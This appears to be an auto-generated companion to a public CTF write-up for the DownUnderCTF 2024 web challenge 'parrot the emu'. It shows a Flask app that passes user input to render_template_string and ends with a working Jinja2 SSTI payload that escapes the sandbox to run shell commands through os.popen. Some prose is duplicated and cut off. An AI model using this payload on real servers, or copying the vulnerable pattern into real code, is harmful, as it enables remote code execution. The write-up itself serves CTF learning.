# parrot the emu

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3189623829F18514`
> Repository: siunam321/CTF-Writeups
> Original path: DownUnderCTF-2024/web/parrot-the-emu/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/parrot-the-emu/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** DownUnderCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 993 solves / 100 points Author: @richighimi Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 993 solves / 100 points Author: @richighimi Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for parrot the emu and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation

## Tools

burpsuite, python, file

## Phases

### enumeration: Enumeration

Index page: In here, we can talk to the Emu named "Parrot" by submitting something? Let's try to submit a random text: Hmm... It seems like we can chat with the Emu, and it'll repeat the same thing that we just submitted? Burp Suite HTTP history: When we click the "Submit" button, it'll send a POST request to / with parameter user_input. There's no much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing this application's

```bash
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/parrot-the-emu)-[2024.07.08|15:11:40(HKT)]
└> file parrot-the-emu.zip
parrot-the-emu.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/parrot-the-emu)-[2024.07.08|15:11:41(HKT)]
└> unzip parrot-the-emu.zip
Archive:  parrot-the-emu.zip
   creating: parrot-the-emu/
   creating: parrot-the-emu/main-app/
   creating: parrot-the-emu/main-app/static/
   creating: parrot-the-emu/main-app/static/css/
  inflating: parrot-the-emu/main-app/static/css/styles.css
   creating: parrot-the-emu/main-app/templates/
  inflating: parrot-the-emu/main-app/templates/index.html
 extracting: parrot-the-emu/main-app/flag
  inflating: parrot-the-emu/main-app/app.py
 extracting: parrot-the-emu/main-app/requirements.txt
```

**Expected:** [...]
    
        Talk to our Emu named Parrot?
        
            {% for speaker, message in chat_log %}
                
                    {{ speaker }}
                    {{ message }}
                
            {% endfor %}
        
        
            Enter something:
            
            Submit
        
    
[...]

### enumeration: Enumeration (command 2)

Index page: In here, we can talk to the Emu named "Parrot" by submitting something? Let's try to submit a random text: Hmm... It seems like we can chat with the Emu, and it'll repeat the same thing that we just submitted? Burp Suite HTTP history: When we click the "Submit" button, it'll send a POST request to / with parameter user_input. There's no much we can do in here. Let's read this web application's source code! In this challenge, we can download a file: After reviewing this application's

```python
from flask import Flask, render_template, request, render_template_string

app = Flask(__name__)

@app.route('/', methods=['GET', 'POST'])
def vulnerable():
    chat_log = []

    if request.method == 'POST':
        user_input = request.form.get('user_input')
        try:
            result = render_template_string(user_input)
        except Exception as e:
            result = str(e)

        chat_log.append(('User', user_input))
        chat_log.append(('Emu', result))
    
    return render_template('index.html', chat_log=chat_log)

if __name__ == '__main__':
    app.run(debug=True, port=80)
```

**Expected:** [...]
    
        Talk to our Emu named Parrot?
        
            {% for speaker, message in chat_log %}
                
                    {{ speaker }}
                    {{ message }}
                
            {% endfor %}
        
        
            Enter something:
            
            Submit
        
    
[...]

### exploitation: Exploitation

To proof we can exploit this SSTI vulnerability on the web application, we can send the following POST request to / with parameter user_input value {{ 7*7 }}: Nice! Our user input $7 * 7$ gets rendered by the Jinja template engine, which is $49$! But... How can we read the flag file's content? In SSTI vulnerability, usually we can achieve Remote Code Execution (RCE). To do so, we need to find a way to escape from the sandbox and recover access the regular Python execution flow by abusing Python'

**Expected:** {% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("ls").read()}}{%endif%}{% endfor %}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `DownUnderCTF-2024/web/parrot-the-emu/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/parrot-the-emu/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
